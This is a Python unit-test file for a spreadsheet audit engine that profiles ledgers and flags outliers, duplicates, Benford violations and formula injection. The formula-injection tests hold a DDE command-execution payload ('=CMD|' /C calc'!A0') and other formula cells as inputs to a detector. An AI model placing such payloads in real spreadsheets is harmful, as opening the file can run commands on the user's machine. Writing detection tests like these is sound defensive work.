"""Unit tests for the deterministic statistical engine (feature 002, US2, T023).

The engine is pure: bytes in, an `AuditOutcome` out, no database. Row indices are the
rows of the sheet, as a spreadsheet numbers them: with the header on row 1, the first data row is 2.
"""

import csv
import dataclasses
import io
import json
import math
import re
import time
import tracemalloc
import zipfile
from collections.abc import Callable, Sequence
from datetime import datetime
from pathlib import Path
from typing import Any, get_args

import pytest
from openpyxl import Workbook, load_workbook
from openpyxl.styles import Font
from openpyxl.worksheet.formula import ArrayFormula

from app.models.anomaly import AnomalyType
from app.models.audit_job import AuditFileFormat
from app.services import executive_report_service, file_validator, statistical_engine
from app.services.demo_seed import build_payables_ledger
from app.services.file_validator import is_formula_injection
from app.services.statistical_engine import (
    BENFORD_CRITICAL_VALUE,
    AuditOutcome,
    Finding,
    SpreadsheetAuditError,
    audit_spreadsheet,
    benford_p_value,
    leading_digit,
    rank_findings,
)
from app.services.workbook_guard import LedgerSheet, LedgerWorkbook

SAMPLE_LEDGER = Path(__file__).resolve().parents[3] / "sample_data" / "demo_ledger_anomalies.csv"

BENFORD_CONFORMING = [30, 18, 12, 10, 8, 7, 6, 5, 4]  # chi2 = 0.1352
BENFORD_MEDIUM = [20, 18, 12, 10, 18, 7, 6, 5, 4]  # chi2 = 16.3616 (0.01 < p < 0.05)
BENFORD_HIGH = [18, 18, 12, 10, 20, 7, 6, 5, 4]  # chi2 = 23.4352 (p < 0.01)


def audit(
    csv_text: str,
    *,
    max_rows: int = 100_000,
    is_demo: bool = False,
    key_columns: list[str] | None = None,
    max_persisted_anomalies: int = 1_000,
) -> AuditOutcome:
    return audit_spreadsheet(
        csv_text.encode(),
        "CSV",
        max_rows=max_rows,
        is_demo=is_demo,
        key_columns=key_columns,
        max_persisted_anomalies=max_persisted_anomalies,
    )


def of_type(outcome: AuditOutcome, anomaly_type: str) -> list[Finding]:
    return [f for f in outcome.anomalies if f.anomaly_type == anomaly_type]


def column_csv(header: str, values: Sequence[object]) -> str:
    return header + "\n" + "".join(f"{value}\n" for value in values)


def benford_values(counts: list[int]) -> list[int]:
    """Distinct values whose leading digits occur `counts[d - 1]` times for d = 1..9."""
    return [digit * 1000 + i for digit, count in enumerate(counts, start=1) for i in range(count)]


def xlsx_bytes(
    build: "dict[str, list[list[object]] | None]", hidden: tuple[str, ...] = ()
) -> bytes:
    """A workbook with one sheet per key (in order); `None` makes an empty sheet."""
    workbook = Workbook()
    workbook.remove(workbook.active)
    for title, rows in build.items():
        sheet = workbook.create_sheet(title)
        for row in rows or []:
            sheet.append(row)
        if title in hidden:
            sheet.sheet_state = "hidden"
    buffer = io.BytesIO()
    workbook.save(buffer)
    return buffer.getvalue()


def audit_xlsx(content: bytes) -> AuditOutcome:
    return audit_spreadsheet(content, "XLSX", max_rows=100_000, is_demo=False)


# --- Loading, row indices and limits ------------------------------------------------------------


def test_counts_rows_and_columns_and_sanitizes_headers() -> None:
    outcome = audit("  Amount ,Amount,\n1,2,3\n4,5,6\n")

    assert outcome.row_count == 2
    assert outcome.column_count == 3
    summary = outcome.metadata_summary
    assert summary.sanitized_headers == ["Amount", "Amount_2", "column_3"]
    assert [c.name for c in summary.columns] == ["Amount", "Amount_2", "column_3"]
    assert [c.raw_name for c in summary.columns] == ["Amount", "Amount", ""]
    assert summary.sheet_name is None


def test_row_indices_are_the_rows_of_the_sheet_with_its_header_and_blank_lines() -> None:
    outcome = audit("\nid,amount\nA,1\n\nB,\nC,3\n")

    assert outcome.row_count == 3
    [missing] = of_type(outcome, "MISSING_VALUE")
    assert (missing.row_index, missing.column_name) == (5, "amount")


def test_a_csv_record_is_one_row_whatever_line_breaks_its_fields_hold() -> None:
    outcome = audit('id,note,amount\nA,"two\nlines",1\nB,x,\n')

    [missing] = of_type(outcome, "MISSING_VALUE")
    assert missing.row_index == 3


def ledger_at(row_of: Callable[[int], int], file_format: AuditFileFormat) -> AuditOutcome:
    """The reference ledger with its row `n` moved to row `row_of(n)`, and nothing in between."""
    with SAMPLE_LEDGER.open(encoding="utf-8", newline="") as source:
        rows = {row_of(number): row for number, row in enumerate(csv.reader(source), start=1)}
    if file_format == "CSV":
        text = io.StringIO()
        csv.writer(text).writerows(rows.get(number, []) for number in range(1, max(rows) + 1))
        content = text.getvalue().encode()
    else:
        workbook = Workbook()
        for number, row in rows.items():
            for column, value in enumerate(row, start=1):
                workbook.active.cell(row=number, column=column, value=value)
        buffer = io.BytesIO()
        workbook.save(buffer)
        content = buffer.getvalue()
    return audit_spreadsheet(content, file_format, max_rows=100_000, is_demo=False)


def moved(finding: Finding, row_of: Callable[[int], int]) -> Finding:
    """What `finding` must say once each row `n` of its sheet is row `row_of(n)`."""
    details = dict(finding.details) if finding.details is not None else None
    if details is not None and "first_row_index" in details:
        details["first_row_index"] = row_of(details["first_row_index"])
        details["duplicate_row_indices"] = [row_of(n) for n in details["duplicate_row_indices"]]

    def text(value: str) -> str:
        return re.sub(r"(?<= row )\d+", lambda match: str(row_of(int(match[0]))), value)

    return dataclasses.replace(
        finding,
        row_index=None if finding.row_index is None else row_of(finding.row_index),
        observed_value=text(finding.observed_value),
        expected_or_threshold=text(finding.expected_or_threshold),
        details=details,
    )


@pytest.mark.parametrize("file_format", ["CSV", "XLSX"])
def test_every_kind_of_finding_counts_the_blank_rows_above_it(file_format: AuditFileFormat) -> None:
    def spread(row: int) -> int:
        return 2 * row + 2  # three blank rows first, then one after each row

    compact = ledger_at(lambda row: row, file_format)
    spaced = ledger_at(spread, file_format)

    assert {finding.anomaly_type for finding in compact.anomalies} == set(get_args(AnomalyType))
    assert spaced.anomalies == [moved(finding, spread) for finding in compact.anomalies]
    # Counts and ratios are about the rows that hold data.
    assert spaced.row_count == compact.row_count == 63
    assert spaced.metadata_summary == compact.metadata_summary


def test_short_rows_are_padded_and_wider_rows_add_columns() -> None:
    outcome = audit("id,amount\nA\nB,2,extra\n")

    assert outcome.column_count == 3
    assert outcome.metadata_summary.sanitized_headers == ["id", "amount", "column_3"]
    missing = {(f.row_index, f.column_name) for f in of_type(outcome, "MISSING_VALUE")}
    assert missing == {(2, "amount"), (2, "column_3")}


def test_a_latin_1_csv_is_decoded() -> None:
    outcome = audit_spreadsheet(
        "vendor,amount\nCaf\xe9 Bom,10\n".encode("latin-1"), "CSV", max_rows=10, is_demo=False
    )

    assert outcome.row_count == 1


@pytest.mark.parametrize(
    "csv_text",
    [
        pytest.param("id,amount\n,\n", id="only-blank-data-row"),
        pytest.param("id,amount\n", id="header-only"),
    ],
)
def test_a_table_without_data_rows_fails(csv_text: str) -> None:
    with pytest.raises(SpreadsheetAuditError, match="no data rows"):
        audit(csv_text)


@pytest.mark.parametrize(
    ("is_demo", "message"),
    [
        (
            False,
            "Spreadsheet exceeds the maximum allowed row limit of 2 rows for standard accounts.",
        ),
        (True, "Spreadsheet exceeds the maximum allowed row limit of 2 rows for demo sessions."),
    ],
)
def test_a_table_over_the_row_limit_fails_with_a_tier_message(is_demo: bool, message: str) -> None:
    with pytest.raises(SpreadsheetAuditError) as excinfo:
        audit("id\nA\nB\nC\n", max_rows=2, is_demo=is_demo)

    assert str(excinfo.value) == message


def test_a_table_exactly_at_the_row_limit_is_audited() -> None:
    assert audit("id\nA\nB\n", max_rows=2).row_count == 2


def test_the_row_limit_message_groups_thousands() -> None:
    with pytest.raises(SpreadsheetAuditError, match="limit of 25,000 rows for demo sessions"):
        audit("id\n" + "A\n" * 25_001, max_rows=25_000, is_demo=True)


def test_an_unparseable_csv_fails_with_a_user_safe_message() -> None:
    # The upload validator only sniffs the first 4 KiB; a NUL byte later breaks the csv reader.
    content = b"id,amount\n" + b"A,1\n" * 2000 + b"B,\x00\n"

    with pytest.raises(SpreadsheetAuditError, match="could not be read"):
        audit_spreadsheet(content, "CSV", max_rows=100_000, is_demo=False)


# --- XLSX ---------------------------------------------------------------------------------------


def test_xlsx_audits_the_first_visible_non_empty_sheet() -> None:
    content = xlsx_bytes(
        {
            "Hidden": [["secret"], [1]],
            "Blank": None,
            "Ledger": [["invoice_id", "amount"], ["INV-1", 10.5], ["INV-2", 20]],
            "Later": [["other"], [1]],
        },
        hidden=("Hidden",),
    )

    outcome = audit_xlsx(content)

    assert outcome.metadata_summary.sheet_name == "Ledger"
    assert outcome.metadata_summary.sanitized_headers == ["invoice_id", "amount"]
    assert outcome.row_count == 2


def test_xlsx_typed_cells_are_profiled() -> None:
    content = xlsx_bytes(
        {
            "Data": [
                ["posted", "approved", "amount"],
                [datetime(2026, 7, 1), True, 1.5],
                [datetime(2026, 7, 2), False, 2],
            ]
        }
    )

    types = {c.name: c.inferred_type for c in audit_xlsx(content).metadata_summary.columns}

    assert types == {"posted": "DATETIME", "approved": "BOOLEAN", "amount": "NUMERIC"}


def test_xlsx_trailing_blank_rows_and_columns_are_ignored() -> None:
    workbook = Workbook()
    sheet = workbook.active
    sheet.append(["id", "amount"])
    sheet.append(["A", 1])
    sheet["E9"] = None  # stretches the sheet dimensions without adding data
    sheet["D8"] = "   "
    buffer = io.BytesIO()
    workbook.save(buffer)

    outcome = audit_xlsx(buffer.getvalue())

    assert (outcome.row_count, outcome.column_count) == (1, 2)


def test_a_workbook_without_a_visible_non_empty_sheet_fails() -> None:
    content = xlsx_bytes({"Hidden": [["id"], ["A"]], "Blank": None}, hidden=("Hidden",))

    with pytest.raises(SpreadsheetAuditError, match="no visible worksheet with data"):
        audit_xlsx(content)


def test_an_unreadable_workbook_fails_with_a_user_safe_message() -> None:
    with pytest.raises(SpreadsheetAuditError, match="could not be read"):
        audit_xlsx(b"PK\x03\x04 not really a workbook")


# --- Column profiles and missing values ---------------------------------------------------------


def test_column_types_are_inferred() -> None:
    outcome = audit(
        "amount,vendor,posted,approved,notes\n"
        '"1,234.50",Acme,2026-07-01,true,\n'
        "-80,Globex,2026-07-02T10:30:00,False,\n"
        "-,Initech,2026-07-03,TRUE,\n"
    )

    types = {c.name: c.inferred_type for c in outcome.metadata_summary.columns}

    assert types == {
        "amount": "NUMERIC",
        "vendor": "CATEGORICAL",
        "posted": "DATETIME",
        "approved": "BOOLEAN",
        "notes": "EMPTY",
    }


def test_numeric_profiles_carry_descriptive_statistics() -> None:
    # Two columns: in a one-column CSV a blank cell is a blank line, which is skipped.
    outcome = audit("id,amount\nA,1\nB,2\nC,3\nD,4\nE,100\nF,\n")

    profile = outcome.metadata_summary.columns[1]
    assert profile.non_null_count == 5
    assert profile.missing_count == 1
    assert profile.missing_ratio == pytest.approx(1 / 6)
    assert profile.unique_count == 5
    assert profile.mean == pytest.approx(22.0)
    assert profile.median == pytest.approx(3.0)
    assert profile.std_dev == pytest.approx(43.617656975128774)
    assert profile.min_value == pytest.approx(1.0)
    assert profile.max_value == pytest.approx(100.0)
    assert profile.iqr == pytest.approx(2.0)
    assert profile.mad == pytest.approx(1.0)


def test_non_numeric_profiles_have_no_statistics() -> None:
    [profile] = audit(column_csv("vendor", ["Acme", "Acme", "Globex"])).metadata_summary.columns

    assert profile.unique_count == 2
    assert (profile.mean, profile.median, profile.std_dev, profile.iqr, profile.mad) == (
        None,
        None,
        None,
        None,
        None,
    )


def test_currency_parentheses_and_percent_literals_are_numeric() -> None:
    outcome = audit(column_csv("amount", ['"-$1,200.00"', "(300.00)", "+12.5%", "- 125.50"]))

    [profile] = outcome.metadata_summary.columns
    assert profile.inferred_type == "NUMERIC"
    assert profile.min_value == pytest.approx(-1200.0)
    assert profile.max_value == pytest.approx(0.125)


def test_missing_cells_are_low_severity_cell_findings() -> None:
    outcome = audit("id,amount\nA,\nB,   \nC,3\n")

    findings = of_type(outcome, "MISSING_VALUE")
    assert [(f.row_index, f.column_name, f.severity) for f in findings] == [
        (2, "amount", "LOW"),
        (3, "amount", "LOW"),
    ]


def test_an_entirely_empty_column_is_one_column_level_finding() -> None:
    outcome = audit("id,notes\nA,\nB,\nC,\n")

    [finding] = of_type(outcome, "MISSING_VALUE")
    assert (finding.row_index, finding.column_name, finding.severity) == (None, "notes", "LOW")


def test_ledger_zero_placeholders_count_as_zero_without_findings() -> None:
    outcome = audit("id,amount\nA,-\nB, - \nC,+\nD,5\nE,6\nF,7\n")

    profile = outcome.metadata_summary.columns[1]
    assert profile.inferred_type == "NUMERIC"
    assert profile.missing_count == 0
    assert profile.min_value == 0.0
    assert outcome.total_anomalies == 0


# --- Formula injection --------------------------------------------------------------------------


def test_formula_cells_are_critical_findings_with_neutralized_values() -> None:
    outcome = audit("id,note\nA,=CMD|' /C calc'!A0\nB,  @SUM(A1)\nC,-125.50\n")

    findings = of_type(outcome, "FORMULA_INJECTION")
    assert [(f.row_index, f.column_name, f.severity) for f in findings] == [
        (2, "note", "CRITICAL"),
        (3, "note", "CRITICAL"),
    ]
    assert findings[0].observed_value == "'=CMD|' /C calc'!A0"
    assert findings[1].observed_value == "'  @SUM(A1)"


def test_formula_cells_are_excluded_from_numeric_analysis() -> None:
    outcome = audit(column_csv("amount", [10, 20, 30, "=1+1"]))

    [profile] = outcome.metadata_summary.columns
    assert profile.inferred_type == "NUMERIC"
    assert profile.non_null_count == 4
    assert profile.mean == pytest.approx(20.0)
    assert len(of_type(outcome, "FORMULA_INJECTION")) == 1


def test_formula_headers_are_critical_column_level_findings() -> None:
    outcome = audit("=cmd,amount\nA,1\n")

    [finding] = of_type(outcome, "FORMULA_INJECTION")
    assert (finding.row_index, finding.column_name, finding.severity) == (None, "'=cmd", "CRITICAL")
    assert finding.observed_value == "'=cmd"


# --- Benford's Law ------------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("value", "digit"),
    [
        (1, 1),
        (123456, 1),
        (0.000456, 4),
        (9.99999999999999, 1),  # rounds to 1.000000000000e+01, not 9
        (5e-300, 5),
        (0.1, 1),
        (987.0, 9),
    ],
)
def test_leading_digit(value: float, digit: int) -> None:
    assert leading_digit(value) == digit


@pytest.mark.parametrize(
    ("chi_square", "p_value"),
    [
        (0.0, 1.0),
        (15.507313, 0.05),
        (20.090235, 0.01),
        (42.5993, 1.0449907782275914e-06),
    ],
)
def test_benford_p_value_is_the_closed_form_df_8_survival(
    chi_square: float, p_value: float
) -> None:
    assert benford_p_value(chi_square) == pytest.approx(p_value, rel=1e-6)


def test_benford_p_value_matches_the_formula_exactly() -> None:
    x = 16.361
    expected = math.exp(-x / 2) * (1 + x / 2 + x**2 / 8 + x**3 / 48)

    assert benford_p_value(x) == expected


def test_a_conforming_column_has_an_analysis_and_no_finding() -> None:
    outcome = audit(column_csv("amount", benford_values(BENFORD_CONFORMING)))

    [analysis] = outcome.metadata_summary.benford_analyses
    assert analysis.column_name == "amount"
    assert analysis.eligible is True
    assert analysis.sample_size == 100
    assert analysis.status == "CONFORMS"
    assert analysis.conforms is True
    assert analysis.critical_value == BENFORD_CRITICAL_VALUE == 15.507313
    assert analysis.chi_square == pytest.approx(0.1352, abs=1e-4)
    assert [d.digit for d in analysis.digit_distribution] == list(range(1, 10))
    assert [d.observed_count for d in analysis.digit_distribution] == BENFORD_CONFORMING
    first = analysis.digit_distribution[0]
    assert first.observed_ratio == pytest.approx(0.30)
    assert first.expected_ratio == pytest.approx(math.log10(2))
    assert first.expected_count == pytest.approx(100 * math.log10(2))
    assert of_type(outcome, "BENFORD_VIOLATION") == []


@pytest.mark.parametrize(
    ("counts", "severity", "chi_square"),
    [(BENFORD_MEDIUM, "MEDIUM", 16.3616), (BENFORD_HIGH, "HIGH", 23.4352)],
)
def test_a_violating_column_is_a_column_level_finding(
    counts: list[int], severity: str, chi_square: float
) -> None:
    outcome = audit(column_csv("amount", benford_values(counts)))

    [analysis] = outcome.metadata_summary.benford_analyses
    assert analysis.status == "VIOLATION"
    assert analysis.conforms is False
    assert analysis.chi_square is not None
    assert analysis.chi_square == pytest.approx(chi_square, abs=1e-4)
    assert analysis.p_value == pytest.approx(benford_p_value(analysis.chi_square))
    [finding] = of_type(outcome, "BENFORD_VIOLATION")
    assert (finding.row_index, finding.column_name, finding.severity) == (None, "amount", severity)
    assert finding.details is not None
    assert finding.details["chi_square"] == analysis.chi_square
    assert finding.details["p_value"] == analysis.p_value
    assert finding.details["sample_size"] == 100


def test_fewer_than_30_positive_values_is_an_insufficient_sample() -> None:
    # 29 positive values; zeros and negatives are not part of the Benford sample.
    values: list[object] = [*range(1, 30), 0, -5, "-"]
    outcome = audit(column_csv("amount", values))

    [analysis] = outcome.metadata_summary.benford_analyses
    assert analysis.eligible is False
    assert analysis.sample_size == 29
    assert analysis.status == "INSUFFICIENT_SAMPLE_SIZE"
    assert (analysis.chi_square, analysis.p_value, analysis.conforms) == (None, None, None)
    assert analysis.critical_value == 15.507313
    assert of_type(outcome, "BENFORD_VIOLATION") == []


def test_only_numeric_columns_get_a_benford_analysis() -> None:
    outcome = audit("vendor,amount\nAcme,1\nGlobex,2\n")

    assert [a.column_name for a in outcome.metadata_summary.benford_analyses] == ["amount"]


# --- Tukey's IQR --------------------------------------------------------------------------------

# Q1 = 12.75, Q3 = 18.25, IQR = 5.5: inner fences [4.5, 26.5], outer upper fence 34.75.
IQR_VALUES = [10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 30, 60]


def test_iqr_flags_values_outside_the_inner_and_outer_fences() -> None:
    outcome = audit(column_csv("amount", IQR_VALUES))

    findings = of_type(outcome, "OUTLIER_IQR")
    assert [(f.row_index, f.column_name, f.severity) for f in findings] == [
        (13, "amount", "HIGH"),  # 60 > 34.75
        (12, "amount", "MEDIUM"),  # 26.5 < 30 <= 34.75
    ]
    medium = findings[1]
    assert medium.observed_value == "30"
    assert medium.details is not None
    assert medium.details["q1"] == 12.75
    assert medium.details["q3"] == 18.25
    assert medium.details["iqr"] == 5.5
    assert medium.details["iqr_lower"] == 4.5
    assert medium.details["iqr_upper"] == 26.5


@pytest.mark.parametrize(
    "values",
    [
        pytest.param([1, 2, 1000], id="fewer-than-4-values"),
        pytest.param([5, 5, 5, 5, 5, 9], id="zero-iqr"),
    ],
)
def test_iqr_needs_4_values_and_a_positive_iqr(values: list[int]) -> None:
    assert of_type(audit(column_csv("amount", values)), "OUTLIER_IQR") == []


# --- Modified Z-score ---------------------------------------------------------------------------


def test_modified_zscore_flags_high_values() -> None:
    outcome = audit(column_csv("amount", IQR_VALUES))  # median 15.5, MAD 3.0

    [finding] = of_type(outcome, "OUTLIER_MODIFIED_ZSCORE")
    assert (finding.row_index, finding.severity) == (13, "HIGH")
    assert finding.details is not None
    assert finding.details["modified_z_score"] == pytest.approx(10.00508333)
    assert finding.details["median"] == 15.5
    assert finding.details["mad"] == 3.0


def test_modified_zscore_flags_medium_values() -> None:
    outcome = audit(column_csv("amount", [10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 33]))

    [finding] = of_type(outcome, "OUTLIER_MODIFIED_ZSCORE")
    assert (finding.row_index, finding.severity) == (12, "MEDIUM")
    assert finding.details is not None
    assert finding.details["modified_z_score"] == pytest.approx(4.047)


@pytest.mark.parametrize(
    ("fives", "severity", "z_score"),
    [(20, "MEDIUM", 4.364357804719849), (30, "HIGH", 5.388159060803247)],
)
def test_zero_mad_falls_back_to_the_standard_zscore(
    fives: int, severity: str, z_score: float
) -> None:
    outcome = audit(column_csv("amount", [5] * fives + [6]))

    [finding] = of_type(outcome, "OUTLIER_MODIFIED_ZSCORE")
    assert (finding.row_index, finding.severity) == (fives + 2, severity)
    assert finding.details is not None
    assert finding.details["method"] == "standard_zscore_fallback"
    assert finding.details["z_score"] == pytest.approx(z_score)


@pytest.mark.parametrize(
    "values",
    [pytest.param([7] * 10, id="constant"), pytest.param([1, 1000], id="fewer-than-3-values")],
)
def test_degenerate_columns_have_no_zscore_findings(values: list[int]) -> None:
    assert of_type(audit(column_csv("amount", values)), "OUTLIER_MODIFIED_ZSCORE") == []


# --- Duplicates ---------------------------------------------------------------------------------


def test_exact_duplicates_after_the_first_occurrence_are_flagged() -> None:
    outcome = audit("id,amount\nA,1\nB,2\nA,1\nA,1\n")

    findings = of_type(outcome, "DUPLICATE_EXACT")
    assert [(f.row_index, f.column_name, f.severity) for f in findings] == [
        (4, None, "MEDIUM"),
        (5, None, "MEDIUM"),
    ]
    assert findings[0].details is not None
    assert findings[0].details["first_row_index"] == 2
    assert findings[0].details["group_size"] == 3
    assert findings[0].details["duplicate_row_indices"] == [2, 4, 5]


def test_exact_duplicates_compare_trimmed_values() -> None:
    outcome = audit("id,amount\nA,1\n A , 1\n")

    assert [f.row_index for f in of_type(outcome, "DUPLICATE_EXACT")] == [3]


def test_partial_duplicates_use_the_caller_key_columns() -> None:
    outcome = audit(
        "ref,vendor,amount\nR1,Acme,10\nR2,Acme,20\nR1,Acme,30\n", key_columns=["ref", "vendor"]
    )

    assert outcome.metadata_summary.key_columns_used == ["ref", "vendor"]
    [finding] = of_type(outcome, "DUPLICATE_PARTIAL")
    assert (finding.row_index, finding.column_name, finding.severity) == (4, None, "HIGH")
    assert finding.details is not None
    assert finding.details["first_row_index"] == 2
    assert finding.details["duplicate_row_indices"] == [2, 4]
    assert finding.details["key_columns"] == ["ref", "vendor"]


def test_caller_key_columns_may_name_raw_headers() -> None:
    outcome = audit(
        "Unnamed: 0,amount,note\nK1,10,a\nK1,20,b\n", key_columns=["Unnamed: 0", "missing"]
    )

    assert outcome.metadata_summary.key_columns_used == ["column_1"]
    assert [f.row_index for f in of_type(outcome, "DUPLICATE_PARTIAL")] == [3]


def test_unmatched_caller_key_columns_fall_back_to_identifier_columns() -> None:
    outcome = audit(
        "invoice_id,vendor_name,amount\nI1,Acme,10\nI1,Globex,20\n", key_columns=["nope"]
    )

    assert outcome.metadata_summary.key_columns_used == ["invoice_id"]
    assert [f.row_index for f in of_type(outcome, "DUPLICATE_PARTIAL")] == [3]


def test_identifier_columns_are_inferred_from_header_tokens() -> None:
    outcome = audit(
        "Txn Ref,vendor_name,Account-No,amount,description\nT1,Acme,AC1,10,x\nT1,Acme,AC1,20,y\n"
    )

    assert outcome.metadata_summary.key_columns_used == ["Txn Ref", "Account-No"]
    assert [f.row_index for f in of_type(outcome, "DUPLICATE_PARTIAL")] == [3]


def test_no_partial_duplicates_when_the_keys_cover_every_column() -> None:
    outcome = audit("id,code\nA,1\nA,1\n")

    assert of_type(outcome, "DUPLICATE_PARTIAL") == []
    assert len(of_type(outcome, "DUPLICATE_EXACT")) == 1


def test_no_partial_duplicates_without_key_columns() -> None:
    outcome = audit("vendor,amount\nAcme,1\nAcme,2\n")

    assert outcome.metadata_summary.key_columns_used == []
    assert of_type(outcome, "DUPLICATE_PARTIAL") == []


def test_identifier_columns_holding_fractional_numbers_are_not_keys() -> None:
    # research.md: inferred keys are "non-float"; a decimal column is a measure, not an id.
    outcome = audit("ref_no,amount,note\n1.5,10,a\n1.5,20,b\n2.25,30,c\n")

    assert outcome.metadata_summary.key_columns_used == []
    assert of_type(outcome, "DUPLICATE_PARTIAL") == []


def test_identifier_columns_holding_whole_numbers_are_keys() -> None:
    outcome = audit("ref_no,amount,note\n1001,10,a\n1001,20,b\n1002,30,c\n")

    assert outcome.metadata_summary.key_columns_used == ["ref_no"]
    assert [f.row_index for f in of_type(outcome, "DUPLICATE_PARTIAL")] == [3]


def test_rows_with_a_missing_key_value_are_not_partial_duplicates() -> None:
    outcome = audit("id,amount\n,1\n,2\n")

    assert of_type(outcome, "DUPLICATE_PARTIAL") == []


def test_exact_duplicates_are_not_also_partial_duplicates() -> None:
    outcome = audit("id,amount\nA,1\nA,1\nA,2\n")

    assert [f.row_index for f in of_type(outcome, "DUPLICATE_EXACT")] == [3]
    [partial] = of_type(outcome, "DUPLICATE_PARTIAL")
    assert partial.row_index == 4
    assert partial.details is not None
    assert partial.details["duplicate_row_indices"] == [2, 4]


# --- Ranking, capping and aggregates ------------------------------------------------------------


def make_finding(
    anomaly_type: str, severity: str, row_index: int | None, column_name: str | None
) -> Finding:
    return Finding(
        anomaly_type=anomaly_type,  # type: ignore[arg-type]
        severity=severity,  # type: ignore[arg-type]
        row_index=row_index,
        column_name=column_name,
        observed_value="x",
        expected_or_threshold="y",
        details=None,
    )


def test_findings_are_ranked_by_severity_then_row_then_column_then_type() -> None:
    findings = [
        make_finding("MISSING_VALUE", "LOW", 1, "a"),
        make_finding("OUTLIER_IQR", "HIGH", 5, "b"),
        make_finding("OUTLIER_IQR", "HIGH", 2, "b"),
        make_finding("DUPLICATE_PARTIAL", "HIGH", 2, None),
        make_finding("BENFORD_VIOLATION", "HIGH", None, "b"),
        make_finding("OUTLIER_IQR", "HIGH", 2, "a"),
        make_finding("OUTLIER_MODIFIED_ZSCORE", "HIGH", 2, "a"),
        make_finding("FORMULA_INJECTION", "CRITICAL", 9, "z"),
        make_finding("DUPLICATE_EXACT", "MEDIUM", 1, None),
    ]

    ranked = rank_findings(findings)

    assert [(f.severity, f.row_index, f.column_name, f.anomaly_type) for f in ranked] == [
        ("CRITICAL", 9, "z", "FORMULA_INJECTION"),
        ("HIGH", None, "b", "BENFORD_VIOLATION"),
        ("HIGH", 2, None, "DUPLICATE_PARTIAL"),
        ("HIGH", 2, "a", "OUTLIER_IQR"),
        ("HIGH", 2, "a", "OUTLIER_MODIFIED_ZSCORE"),
        ("HIGH", 2, "b", "OUTLIER_IQR"),
        ("HIGH", 5, "b", "OUTLIER_IQR"),
        ("MEDIUM", 1, None, "DUPLICATE_EXACT"),
        ("LOW", 1, "a", "MISSING_VALUE"),
    ]


def test_persisted_findings_are_capped_but_totals_are_exact() -> None:
    outcome = audit(
        "id,note\n" + "".join(f"R{i},\n" for i in range(10)) + "R10,=1+1\n",
        max_persisted_anomalies=3,
    )

    summary = outcome.metadata_summary
    assert outcome.total_anomalies == summary.total_detected_anomalies == 11
    assert summary.persisted_anomaly_count == 3
    assert len(outcome.anomalies) == 3
    assert outcome.anomalies[0].anomaly_type == "FORMULA_INJECTION"
    assert [f.row_index for f in outcome.anomalies[1:]] == [2, 3]
    assert summary.anomaly_counts_by_type["MISSING_VALUE"] == 10
    assert summary.anomaly_counts_by_type["FORMULA_INJECTION"] == 1
    assert summary.anomaly_counts_by_type["OUTLIER_IQR"] == 0
    assert summary.anomaly_counts_by_severity == {"CRITICAL": 1, "HIGH": 0, "MEDIUM": 0, "LOW": 10}


def test_the_default_cap_is_1000_persisted_findings() -> None:
    outcome = audit_spreadsheet(
        # The one filled note keeps the column from being EMPTY (a single column-level finding).
        ("id,note\n" + "".join(f"R{i},\n" for i in range(1_200)) + "R1200,x\n").encode(),
        "CSV",
        max_rows=100_000,
        is_demo=False,
    )

    assert outcome.total_anomalies == 1_200
    assert len(outcome.anomalies) == 1_000
    assert outcome.metadata_summary.persisted_anomaly_count == 1_000


def test_observed_values_are_never_executable_formulas() -> None:
    outcome = audit(
        "id,amount,note\n=HYPERLINK(1),1,a\n=HYPERLINK(1),2,b\n=HYPERLINK(1),2,b\n",
        key_columns=["id"],
    )

    assert {f.anomaly_type for f in outcome.anomalies} >= {
        "FORMULA_INJECTION",
        "DUPLICATE_PARTIAL",
        "DUPLICATE_EXACT",
    }
    assert all(not is_formula_injection(f.observed_value) for f in outcome.anomalies)


def test_the_summary_is_json_safe_when_statistics_overflow() -> None:
    outcome = audit(column_csv("amount", ["1e308", "1e308", "1e308"]))

    dumped = outcome.metadata_summary.model_dump(mode="json")
    json.dumps(dumped, allow_nan=False)  # raises on NaN / Infinity
    assert dumped["columns"][0]["mean"] is None


# --- Golden reference ledger (sample_data/demo_ledger_anomalies.csv, T003) ----------------------


def golden() -> AuditOutcome:
    return audit_spreadsheet(SAMPLE_LEDGER.read_bytes(), "CSV", max_rows=100_000, is_demo=False)


def test_the_reference_ledger_produces_the_seeded_findings() -> None:
    outcome = golden()

    assert (outcome.row_count, outcome.column_count) == (63, 7)
    found = sorted(
        (f.anomaly_type, f.severity, f.row_index, f.column_name) for f in outcome.anomalies
    )
    assert found == sorted(
        [
            ("BENFORD_VIOLATION", "HIGH", None, "amount"),
            ("OUTLIER_IQR", "HIGH", 56, "amount"),
            ("OUTLIER_IQR", "HIGH", 57, "amount"),
            ("OUTLIER_MODIFIED_ZSCORE", "HIGH", 56, "amount"),
            ("OUTLIER_MODIFIED_ZSCORE", "HIGH", 57, "amount"),
            ("DUPLICATE_EXACT", "MEDIUM", 63, None),
            ("DUPLICATE_PARTIAL", "HIGH", 64, None),
            ("MISSING_VALUE", "LOW", 59, "cost_center"),
            ("MISSING_VALUE", "LOW", 61, "cost_center"),
            ("MISSING_VALUE", "LOW", 60, "invoice_date"),
            ("MISSING_VALUE", "LOW", 61, "invoice_date"),
            ("FORMULA_INJECTION", "CRITICAL", 62, "description"),
        ]
    )
    summary = outcome.metadata_summary
    # Ruling 2 (T029a): invoice_date is temporal, so it is no longer an inferred key.
    assert summary.key_columns_used == ["invoice_id", "vendor_code"]
    [benford] = summary.benford_analyses
    assert benford.sample_size == 62
    assert [d.observed_count for d in benford.digit_distribution] == [16, 9, 5, 21, 3, 3, 2, 1, 2]
    assert benford.chi_square == pytest.approx(42.5993, abs=1e-4)
    assert benford.p_value == pytest.approx(1.045e-06, rel=1e-3)
    [iqr_56] = [f for f in of_type(outcome, "OUTLIER_IQR") if f.row_index == 56]
    assert iqr_56.details is not None
    assert (iqr_56.details["q1"], iqr_56.details["q3"]) == (2047.87, 4991.25)
    [mz_56] = [f for f in of_type(outcome, "OUTLIER_MODIFIED_ZSCORE") if f.row_index == 56]
    assert mz_56.details is not None
    assert mz_56.details["median"] == 4150.0
    assert mz_56.details["mad"] == pytest.approx(1669.80)
    assert mz_56.details["modified_z_score"] == pytest.approx(74.04, abs=0.01)
    [exact] = of_type(outcome, "DUPLICATE_EXACT")
    assert exact.details is not None
    assert exact.details["first_row_index"] == 7
    [partial] = of_type(outcome, "DUPLICATE_PARTIAL")
    assert partial.details is not None
    assert partial.details["duplicate_row_indices"] == [14, 64]
